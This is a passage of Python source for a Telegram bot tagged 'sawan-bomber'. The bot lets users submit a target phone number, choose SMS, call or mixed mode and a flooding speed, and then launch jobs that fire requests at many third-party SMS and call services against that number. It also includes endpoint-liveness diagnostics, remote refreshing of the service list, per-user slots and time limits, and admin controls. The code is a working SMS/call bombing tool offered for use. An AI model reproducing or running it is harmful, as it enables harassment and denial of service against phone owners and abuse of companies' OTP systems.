    return R(T["stats"], sms=len(SERVICES["sms"]), call=len(SERVICES["call"]),
             mix=mix_count(), alive=len(ALIVE), running=running_of(uid),
             status="on" if GLOBAL_ON else "off")


def plan_text(uid):
    role = "ᴀᴅᴍɪɴ" if uid in ADMINS else "ᴜsᴇʀ"
    return R(T["plan"], role=role, limit=fmt_sec(time_limit(uid)),
             slots=slot_limit(uid), running=running_of(uid))


def admin_text(uid):
    return R(T["admin_panel"], status="on" if GLOBAL_ON else "off",
             sms=len(SERVICES["sms"]), call=len(SERVICES["call"]),
             mix=mix_count(),
             alive=len(ALIVE), running=running_of(uid),
             ulimit=fmt_sec(CFG["limit_user"]), uslots=CFG["slots_user"],
             alimit=fmt_sec(CFG["limit_admin"]), aslots=CFG["slots_admin"],
             dspeed=CFG.get("default_speed", "NORMAL"))


# ──────────────────────────────  HANDLERS  ──────────────────────────

dp = Dispatcher()


# ─────────  PRIVATE CHANNEL · JOIN REQUEST AUTO-APPROVE  ────────────

async def on_join_request(req):
    """private channel me join request aayi → bot khud verify + approve"""
    try:
        chat = getattr(req, "chat", None)
        user = getattr(req, "from_user", None)
        chat_id = getattr(chat, "id", None)
        uid = getattr(user, "id", None)
        if not chat_id or not uid:
            return
        ch = _ch_find(chat_id)
        if ch is None:
            return
        if not CH.get("auto", True):
            return

        title = ch_label(ch)
        already = False
        try:
            mem = await BOT.get_chat_member(chat_id, uid)
            st = str(getattr(mem, "status", "") or "").lower()
            already = (st in ("creator", "administrator", "member", "owner")
                       or bool(getattr(mem, "is_member", False)))
        except Exception:
            already = False

        ok = already
        if not already:
            try:
                await BOT.approve_chat_join_request(chat_id, uid)
                ok = True
            except Exception as ex:
                low = str(ex).lower()
                if "already" in low or "participant" in low or "member" in low:
                    ok = True
                else:
                    print("[jr approve]", ex)

        if ok:
            JOIN_CACHE.pop(uid, None)
            await send_msg(uid, R(T["jr_ok"], ch=html.escape(title)))
        else:
            await send_msg(uid, R(T["jr_fail"], ch=html.escape(title)))
    except Exception as ex:
        print("[join req]", ex)


def _register_join_request(handler):
    # aiogram 3: type import ki zarurat nahi — observer khud event pakadta hai
    try:
        dp.chat_join_request()(handler)
        return True
    except Exception as ex:
        print("[jr reg1]", ex)
    try:
        if hasattr(dp, "register_chat_join_request_handler"):
            dp.register_chat_join_request_handler(handler)
            return True
    except Exception as ex:
        print("[jr reg2]", ex)
    try:
        @dp.update()
        async def _jr_raw(update):
            jr = getattr(update, "chat_join_request", None)
            if jr is not None:
                await handler(jr)
        return True
    except Exception as ex:
        print("[jr reg3]", ex)
    return False


_register_join_request(on_join_request)


@dp.message(CommandStart())
async def h_start(m: Message):
    uid = m.from_user.id
    PENDING.pop(uid, None)
    DRAFT.pop(uid, None)
    ADMIN_EDIT.pop(uid, None)
    CH_WAIT.pop(uid, None)
    EMOJI_WAIT.pop(uid, None)
    ok, missing = await check_join(uid, force=True)
    if not ok:
        await m.answer(gate_text(missing), reply_markup=kb_gate(missing),
                       parse_mode="HTML", disable_web_page_preview=True)
        return
    await m.answer(start_text(uid), reply_markup=kb_main(uid), parse_mode="HTML",
                   disable_web_page_preview=True)


@dp.message(Command("help"))
async def h_help(m: Message):
    if await need_join(m):
        return
    await m.answer(R(T["help_msg"]), parse_mode="HTML")


@dp.message(Command("id"))
async def h_id(m: Message):
    await m.answer(R(T["id_msg"], uid=m.from_user.id), parse_mode="HTML")


@dp.message(Command("emtest"))
async def h_emtest(m: Message):
    ents = (getattr(m, "entities", None) or []) + (getattr(m, "caption_entities", None) or [])
    ids = grab_emoji_ids(m)
    lines = [f"text: <code>{html.escape(m.text or m.caption or '')}</code>"]
    for e in ents:
        cid = getattr(e, "custom_emoji_id", None)
        lines.append(f"· {getattr(e, 'type', '')}" + (f" → <code>{cid}</code>" if cid else ""))
    st = getattr(m, "sticker", None)
    if st is not None:
        lines.append(f"· sticker → <code>{html.escape(str(getattr(st, 'custom_emoji_id', None) or '-'))}</code>")
    if ids:
        lines.append(f"{E('ok')} <b>custom emoji mila:</b> <code>{html.escape(ids[0])}</code>")
    else:
        lines.append("❌ <b>custom_emoji entity nahi aayi</b>\n<i>ye normal emoji hai</i>")
    await m.answer("\n".join(lines), parse_mode="HTML")


@dp.message(Command("plan"))
async def h_plan(m: Message):
    if await need_join(m):
        return
    await m.answer(plan_text(m.from_user.id), parse_mode="HTML")


@dp.message(Command("admin"))
async def h_admin(m: Message):
    uid = m.from_user.id
    if uid not in ADMINS:
        await m.answer(R(T["unknown"]), parse_mode="HTML")
        return
    await m.answer(admin_text(uid), reply_markup=kb_admin(), parse_mode="HTML")


@dp.message(Command("cancel"))
async def h_cancel(m: Message):
    uid = m.from_user.id
    if ADMIN_EDIT.pop(uid, None):
        await m.answer(R(T["adm_cancelled"]), parse_mode="HTML")
    else:
        await m.answer(R(T["unknown"]), parse_mode="HTML")


@dp.message(Command("stop"))
async def h_stop(m: Message):
    uid = m.from_user.id
    jids = list(USER_JOBS.get(uid, []))
    if not jids:
        await m.answer(R(T["nothing_running"]), parse_mode="HTML")
        return
    for jid in jids:
        j = JOBS.get(jid)
        if j:
            j.stop = True
    await m.answer(R(T["stopped_ok"]), parse_mode="HTML")


BUILD_TAG = "sawan-bomber-2026-12-28-01"  # ye line badlo to pata chal jayega kaunsa build chal raha hai


@dp.message(Command("version"))
async def h_version(m: Message):
    await m.answer(
        f"🏷 <b>Build:</b> <code>{html.escape(BUILD_TAG)}</code>\n"
        f"📄 texts.json override keys: <code>{len(T_OVERRIDES)}</code>\n"
        f"📺 channels: <code>{len(CH.get('list') or [])}</code>",
        parse_mode="HTML")


@dp.message(Command("diag"))
async def h_diag(m: Message):
    if await need_join(m):
        return
    parts = (m.text or "").split()
    phone = parts[1] if len(parts) > 1 else "9876543210"
    ph = phone_ctx(phone)

    sms_list = list(SERVICES["sms"])
    call_list = list(SERVICES["call"])
    total = len(sms_list) + len(call_list)
    if not total:
        await m.answer(R(T["no_pool"]), parse_mode="HTML")
        return

    msg = await m.answer(R(T["diag_running"], n=total), parse_mode="HTML")
    t0 = time.time()
    session = aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=40))
    sem = asyncio.Semaphore(60)

    async def check(ep):
        async with sem:
            try:
                st, body = await fire(session, ep, ph)
            except Exception:
                return False
            hit, alive = judge(st, body, ep["ind"])
            return alive

    async def run_all(lst):
        res = await asyncio.gather(*[check(e) for e in lst])
        n = 0
        for e, ok in zip(lst, res):
            if ok:
                n += 1
                ALIVE.add(e["key"])
        return n

    try:
        sms_alive, call_alive = await asyncio.gather(run_all(sms_list), run_all(call_list))
    finally:
        await session.close()

    save_alive()
    load_order = ALIVE
    txt = R(T["diag_done"], sms_alive=sms_alive, sms_all=len(sms_list),
            call_alive=call_alive, call_all=len(call_list),
            sec=int(time.time() - t0))
    try:
        await msg.edit_text(txt, parse_mode="HTML")
    except Exception:
        await m.answer(txt, parse_mode="HTML")


BUTTON_ONLY_KEYS = {
    "back", "btn_adm_back", "btn_admin", "btn_alimit", "btn_aslots", "btn_call",
    "btn_cancel", "btn_channels", "btn_diag", "btn_dspeed", "btn_guide", "btn_mix",
    "btn_off", "btn_on", "btn_plan", "btn_reload", "btn_sms", "btn_speeds",
    "btn_start", "btn_stats", "btn_stop", "btn_texts", "btn_txtdefault",
    "btn_ulimit", "btn_uslots",
}


async def admin_apply_input(m: Message, key: str):
    global SPEEDS, RATE
    uid = m.from_user.id
    txt = (m.text or "").strip()
    if key.startswith("txt:"):
        tk = key.split(":", 1)[1]
        if tk not in T:
            ADMIN_EDIT.pop(uid, None)
            return
        if not txt and not (m.caption or ""):
            await m.answer(R(T["adm_bad_input"], howto="text bhejo"), parse_mode="HTML")
            return
        # premium/custom emoji ko HTML me preserve karo (get_rich_text)
        # → jo admin bheje bilkul wahi emoji-id save + send hota hai
        rich = get_rich_text(m).strip()
        if not rich:
            await m.answer(R(T["adm_bad_input"], howto="text bhejo"), parse_mode="HTML")
            return

        is_button = tk in BUTTON_ONLY_KEYS
        # button ho ya message, dono ke liye rich HTML (tg-emoji samet) hi save karo —
        # button-wale keys ke liye kbm()/_btn_icon() ise khud icon me convert kar lega.
        txt = rich

        T[tk] = txt
        T_OVERRIDES[tk] = txt
        save_texts()
        ADMIN_EDIT.pop(uid, None)
        await m.answer(R(T["texts_saved"], key=tk), parse_mode="HTML")

        if is_button:
            # asli button bana ke dikhao — yahi sabse pakka proof hai ki icon lagi ya nahi
            test_btn = IB(txt, cb="noop")
            await m.answer("👇 Yahi button ab aisa dikhega:",
                           reply_markup=kbm([[test_btn]]), parse_mode="HTML")
        else:
            # proof: jo save hua wahi wapas bhejo (emoji check karne ke liye)
            sent_ids = sorted(re.findall(r'emoji-id="([^"]+)"', txt))
            proof = await m.answer(txt, parse_mode="HTML", disable_web_page_preview=True)
            back_ids = sorted(str(getattr(e, "custom_emoji_id", "") or "")
                               for e in (getattr(proof, "entities", None) or [])
                               if getattr(e, "type", "") == "custom_emoji")
            diag = emoji_check_text(sent_ids, back_ids)
            if diag:
                await m.answer(diag, parse_mode="HTML")
        pages = max(1, (len(TEXT_KEYS) + TXT_PER_PAGE - 1) // TXT_PER_PAGE)
        await m.answer(R(T["texts_menu"], page=1, pages=pages, n=len(TEXT_KEYS)),
                       reply_markup=kb_texts(0), parse_mode="HTML")
        return
    label, cur, howto = adm_field_info(key)
    ok = False
    val = ""
    if key in ("limit_user", "limit_admin"):
        sec = parse_duration(txt)
        if sec and 10 <= sec <= 30 * 86400:
            CFG[key] = int(sec)
            val = fmt_sec(sec)
            ok = True
    elif key in ("slots_user", "slots_admin"):
        if txt.isdigit() and 1 <= int(txt) <= 50:
            CFG[key] = int(txt)
            val = str(int(txt))
            ok = True
    elif key.startswith("speed:"):
        name = key.split(":", 1)[1]
        if name in RATE and txt.isdigit() and 1 <= int(txt) <= 5000:
            for i, (n, _) in enumerate(CFG["speeds"]):
                if n == name:
                    CFG["speeds"][i][1] = int(txt)
            SPEEDS = [(n, int(r)) for n, r in CFG["speeds"]]
            RATE = dict(SPEEDS)
            val = f"{txt}/s"
            ok = True
    if not ok:
        await m.answer(R(T["adm_bad_input"], howto=howto), parse_mode="HTML")
        return
    save_cfg()
    ADMIN_EDIT.pop(uid, None)
    await m.answer(R(T["adm_saved"], label=label, val=val), parse_mode="HTML")
    await m.answer(admin_text(uid), reply_markup=kb_admin(), parse_mode="HTML")


@dp.callback_query()
async def h_cb(cb: CallbackQuery):
    uid = cb.from_user.id
    data = cb.data or ""
    msg = cb.message
    try:
        await cb.answer()
    except Exception:
        pass
    if not msg:
        return

    async def show(text, kb=None):
        await edit_msg(msg.chat.id, msg.message_id, text, kb)

    if not data.startswith("adm:ch"):
        CH_WAIT.pop(uid, None)
    if not data.startswith("adm:em"):
        EMOJI_WAIT.pop(uid, None)

    if data == "vrf":
        ok, missing = await check_join(uid, force=True)
        if ok:
            await show(start_text(uid), kb_main(uid))
        else:
            await show(gate_text(missing), kb_gate(missing))
        return

    if uid not in ADMINS:
        ok, _ms = await check_join(uid)
        if not ok:
            await show(gate_text(None), kb_gate())
            return

    if not (data.startswith("adm:edit:") or data.startswith("adm:sp:")
            or data.startswith("adm:txt:") or data.startswith("adm:txr:")):
        ADMIN_EDIT.pop(uid, None)

    if data == "menu":
        PENDING.pop(uid, None)
        await show(start_text(uid), kb_main(uid))
        return

    if data in ("m:sms", "m:call", "m:mix"):
        PENDING[uid] = data.split(":", 1)[1]
        await show(R(T["ask_number"]), kb_back())
        return

    if data == "stats":
        await show(stats_text(uid), kb_back())
        return

    if data == "guide":
        await show(R(T["guide"]), kb_back())
        return

    if data == "plan":
        await show(plan_text(uid), kb_back())
        return

    if data == "diagmenu":
        await show(R(T["diag_prompt"]), kb_back())
        return

    if data == "draft":
        if uid not in DRAFT:
            await show(start_text(uid), kb_main(uid))
            return
        await show(draft_text(uid), kb_target(uid))
        return

    if data == "spmenu":
        if uid not in DRAFT:
            await show(start_text(uid), kb_main(uid))
            return
        await show(R(T["speed_menu"]), kb_speed())
        return

    if data.startswith("sp:"):
        name = data.split(":", 1)[1]
        if name not in RATE:
            return
        if uid not in DRAFT:
            await show(start_text(uid), kb_main(uid))
            return
        DRAFT[uid]["speed"] = name
        await show(draft_text(uid), kb_target(uid))
        return

    if data == "go":
        await do_start(cb, msg)
        return

    if data.startswith("stop:"):
        try:
            jid = int(data.split(":", 1)[1])
        except Exception:
            return
        j = JOBS.get(jid)
        if j and j.uid == uid or (j and uid in ADMINS):
            j.stop = True
            await show(R(T["stopped_ok"]), None)
        return

    if data.startswith("adm:edit:") and uid in ADMINS:
        key = data.split(":", 2)[2]
        label, cur, howto = adm_field_info(key)
        if not label:
            return
        ADMIN_EDIT[uid] = key
        await show(R(T["adm_edit_prompt"], label=label, cur=cur, howto=howto),
                   kb_adm_prompt())
        return

    if data.startswith("adm:txts") and uid in ADMINS:
        page = 0
        parts = data.split(":")
        if len(parts) > 1 and parts[1].isdigit():
            page = int(parts[1])
        pages = max(1, (len(TEXT_KEYS) + TXT_PER_PAGE - 1) // TXT_PER_PAGE)
        page = max(0, min(page, pages - 1))
        await show(R(T["texts_menu"], page=page + 1, pages=pages, n=len(TEXT_KEYS)),
                   kb_texts(page))
        return

    if data.startswith("adm:txt:") and uid in ADMINS:
        key = data.split(":", 2)[2]
        if key not in T:
            return
        ADMIN_EDIT[uid] = "txt:" + key
        cur = html.escape(plain_preview(str(T[key])))
        await show(R(T["texts_prompt"], key=key, cur=cur),
                   kb_adm_txt(key))
        return

    if data.startswith("adm:txr:") and uid in ADMINS:
        key = data.split(":", 2)[2]
        if key not in T:
            return
        T[key] = T_DEFAULT.get(key, T[key])
        T_OVERRIDES.pop(key, None)
        save_texts()
        await show(R(T["texts_reset"], key=key), kb_texts(0))
        return

    if data == "adm:speeds" and uid in ADMINS:
        await show(R(T["adm_speed_menu"]), kb_admin_speeds())
        return

    if data == "adm:dspeed" and uid in ADMINS:
        await show(R(T["adm_dspeed_menu"]), kb_admin_dspeed())
        return

    if data.startswith("adm:sp:") and uid in ADMINS:
        name = data.split(":", 2)[2]
        if name not in RATE:
            return
        ADMIN_EDIT[uid] = f"speed:{name}"
        label, cur, howto = adm_field_info(f"speed:{name}")
        await show(R(T["adm_edit_prompt"], label=label, cur=cur, howto=howto),
                   kb_adm_prompt())
        return

    if data.startswith("adm:dsp:") and uid in ADMINS:
        name = data.split(":", 2)[2]
        if name not in RATE:
            return
        CFG["default_speed"] = name
        save_cfg()
        await show(admin_text(uid), kb_admin())
        return

    if data == "adm:cancel" and uid in ADMINS:
        ADMIN_EDIT.pop(uid, None)
        await show(admin_text(uid), kb_admin())
        return

    if data == "adm" and uid in ADMINS:
        await show(admin_text(uid), kb_admin())
        return

    if data == "adm:on" and uid in ADMINS:
        global GLOBAL_ON
        GLOBAL_ON = True
        await show(admin_text(uid), kb_admin())
        return

    if data == "adm:off" and uid in ADMINS:
        GLOBAL_ON = False
        await show(admin_text(uid), kb_admin())
        return

    if data == "adm:ch" and uid in ADMINS:
        await show(ch_admin_text(), kb_ch_admin())
        return

    if data == "adm:ch:add" and uid in ADMINS:
        if len(CH.get("list") or []) >= CH_MAX:
            await show(R(T["ch_full"], max=CH_MAX), kb_ch_admin())
            return
        CH_WAIT[uid] = 1
        await show(R(T["ch_prompt"]), kb_adm_prompt())
        return

    if data.startswith("adm:ch:edit:") and uid in ADMINS:
        key = data.split(":", 3)[3]
        await show(ch_edit_text(key), kb_ch_edit(key))
        return

    if data.startswith("adm:ch:name:") and uid in ADMINS:
        key = data.split(":", 3)[3]
        CH_WAIT[uid] = ("name", key)
        await show("✏️ Naya naam bhejo (premium emoji bhi bhej sakte ho, wahi save hogi):",
                   kb_adm_prompt())
        return

    if data.startswith("adm:ch:btn:") and uid in ADMINS:
        key = data.split(":", 3)[3]
        CH_WAIT[uid] = ("btn", key)
        await show("🔤 Join button ka text bhejo (plain text):", kb_adm_prompt())
        return

    if data.startswith("adm:ch:color:") and uid in ADMINS:
        key = data.split(":", 3)[3]
        ch = _ch_find_key(key)
        if ch:
            cur = str(ch.get("color") or "green")
            nxt = COLOR_CYCLE[(COLOR_CYCLE.index(cur) + 1) % len(COLOR_CYCLE)] if cur in COLOR_CYCLE else "green"
            ch["color"] = nxt
            save_channels()
            await show(ch_edit_text(key), kb_ch_edit(key))
        return

    if data.startswith("adm:ch:del:") and uid in ADMINS:
        key = data.split(":", 3)[3]
        lst = CH.get("list") or []
        new_lst = [c for c in lst if ch_key(c) != str(key)]
        if len(new_lst) != len(lst):
            CH["list"] = new_lst
            save_channels()
            JOIN_CACHE.clear()
            await show(ch_admin_text(), kb_ch_admin())
        return

    if data in ("adm:ch:on", "adm:ch:off") and uid in ADMINS:
        CH["on"] = data.endswith(":on")
        save_channels()
        JOIN_CACHE.clear()
        await show(ch_admin_text(), kb_ch_admin())
        return

    if data == "adm:ch:auto" and uid in ADMINS:
        CH["auto"] = not bool(CH.get("auto", True))
        save_channels()
        await show(ch_admin_text(), kb_ch_admin())
        return

    if data == "adm:ch:link" and uid in ADMINS:
        got = await ch_refresh_links()
        if got:
            txt = "\n".join(f"· <b>{html.escape(n)}</b>\n  <code>{html.escape(l)}</code>"
                             for n, l in got)
            await show(R(T["ch_link_ok"], links=txt), kb_ch_admin())
        else:
            await show(R(T["ch_link_none"]), kb_ch_admin())
        return

    if data == "adm:em" and uid in ADMINS:
        await show(em_admin_text(), kb_em_admin())
        return

    if data.startswith("adm:em:p:") and uid in ADMINS:
        key = data.split(":")[3]
        if key in PE:
            EMOJI_WAIT[uid] = key
            await show(R(T["em_prompt"], key=key, em=PE[key][0]), kb_adm_prompt())
        return

    if data == "adm:em:bulk" and uid in ADMINS:
        EMOJI_WAIT[uid] = "bulk"
        await show(R(T["em_bulk_prompt"], keys=", ".join(PE_KEYS)), kb_adm_prompt())
        return

    if data == "adm:em:pack" and uid in ADMINS:
        EMOJI_WAIT[uid] = "pack"
        await show(R(T["em_pack_prompt"]), kb_adm_prompt())
        return

    if data == "adm:reload" and uid in ADMINS:
        await show("<i>reloading…</i>", None)
        await load_all()
        await show(R(T["reloaded"], sms=len(SERVICES["sms"]), call=len(SERVICES["call"])),
                   kb_admin())
        return


def draft_text(uid: int) -> str:
    d = DRAFT[uid]
    return R(T["target"], phone=d["phone"],
             mode=mode_label(d["mode"]),
             speed=d["speed"], rate=RATE.get(d["speed"], 15),
             limit=fmt_sec(time_limit(uid)))


async def do_start(cb: CallbackQuery, msg):
    uid = cb.from_user.id
    d = DRAFT.get(uid)
    if not d:
        await edit_msg(msg.chat.id, msg.message_id, start_text(uid), kb_main(uid))
        return
    if not GLOBAL_ON:
        await edit_msg(msg.chat.id, msg.message_id, R(T["global_off"]), None)
        return
    if running_of(uid) >= slot_limit(uid):
        await edit_msg(msg.chat.id, msg.message_id,
                       R(T["slot_full"], slots=slot_limit(uid)), kb_main(uid))
        return

    job = Job(new_jid(), uid, msg.chat.id, d["phone"], d["mode"],
              d["speed"], time_limit(uid))
    JOBS[job.jid] = job
    USER_JOBS.setdefault(uid, []).append(job.jid)
    DRAFT.pop(uid, None)
    await edit_msg(msg.chat.id, msg.message_id, "<i>starting…</i>", None)
    asyncio.create_task(run_job(BOT, job))


@dp.message(F.text)
async def h_text(m: Message):
    uid = m.from_user.id
    txt = (m.text or "").strip()

    if uid in ADMINS and uid not in CH_WAIT and PACK_RE.search(txt):
        if uid in EMOJI_WAIT and EMOJI_WAIT.get(uid) not in ("bulk", "pack"):
            await em_set_from_msg(m)
        else:
            await em_import_packs(m)
        return

    if uid in ADMINS and (uid in CH_WAIT or uid in EMOJI_WAIT):
        if txt.startswith("/"):
            CH_WAIT.pop(uid, None)
            EMOJI_WAIT.pop(uid, None)
            await m.answer("<i>cancel</i>", parse_mode="HTML")
            return
        if uid in CH_WAIT:
            w = CH_WAIT[uid]
            if isinstance(w, tuple):
                await ch_edit_from_msg(m, w[0], w[1])
            else:
                await ch_add_from_msg(m)
            return
        if uid in EMOJI_WAIT:
            await em_set_from_msg(m)
            return

    if uid in ADMIN_EDIT:
        if uid in ADMINS:
            await admin_apply_input(m, ADMIN_EDIT[uid])
        else:
            ADMIN_EDIT.pop(uid, None)
        return

    if await need_join(m):
        return

    mode = PENDING.get(uid)
    if not mode:
        await m.answer(R(T["unknown"]), reply_markup=kb_main(uid), parse_mode="HTML")
        return
    phone = parse_phone(m.text or "")
    if not phone:
        await m.answer(R(T["bad_number"]), parse_mode="HTML")
        return
    if running_of(uid) >= slot_limit(uid):
        await m.answer(R(T["slot_full"], slots=slot_limit(uid)), parse_mode="HTML")
        return
    old_speed = DRAFT.get(uid, {}).get("speed", CFG.get("default_speed", "NORMAL"))
    DRAFT[uid] = {"mode": mode, "phone": phone, "speed": old_speed}
    PENDING.pop(uid, None)
    await m.answer(draft_text(uid), reply_markup=kb_target(uid), parse_mode="HTML",
                   disable_web_page_preview=True)


@dp.message(F.sticker)
async def h_sticker(m: Message):
    uid = m.from_user.id
    if uid in ADMINS and uid in EMOJI_WAIT:
        await em_set_from_msg(m)


@dp.message()
async def h_other(m: Message):
    uid = m.from_user.id
    if uid in ADMINS and uid in CH_WAIT:
        w = CH_WAIT[uid]
        if isinstance(w, tuple):
            await ch_edit_from_msg(m, w[0], w[1])
        else:
            await ch_add_from_msg(m)
        return
    if uid in ADMINS and uid in EMOJI_WAIT:
        await em_set_from_msg(m)
        return
    if uid in ADMINS and uid in ADMIN_EDIT:
        await admin_apply_input(m, ADMIN_EDIT[uid])
        return


# ──────────────────────────────  BOOT  ──────────────────────────────

async def load_all():
    load_services()
    if not SERVICES["sms"] and not SERVICES["call"]:
        # last resort: try to fetch public lists
        try:
            await fetch_remote()
            load_services()
        except Exception as ex:
            print("[boot fetch]", ex)


async def _run():
    global BOT
    token = read_token()
    if not token:
        print("[!] token.txt me bot token daalo")
        return
    BOT = Bot(token=token)

    load_alive()
    await load_all()

    # remote refresh in background
    async def refresher():
        while True:
            try:
                if (not REMOTE_FILE.exists() or
                        time.time() - REMOTE_FILE.stat().st_mtime > REMOTE_TTL):
                    n = await fetch_remote()
                    if n:
                        load_services()
            except Exception as ex:
                print("[refresh]", ex)
            await asyncio.sleep(3600)

    asyncio.create_task(refresher())

    try:
        await dp.start_polling(BOT)
    finally:
        pass


def main():
    try:
        import uvloop
        uvloop.install()
    except Exception:
        pass
    asyncio.run(_run())


if __name__ == "__main__":
    while True:
        try:
            main()
            time.sleep(3)
        except KeyboardInterrupt:
            break
        except Exception as ex:
            print("[crash]", repr(ex))
            time.sleep(5)
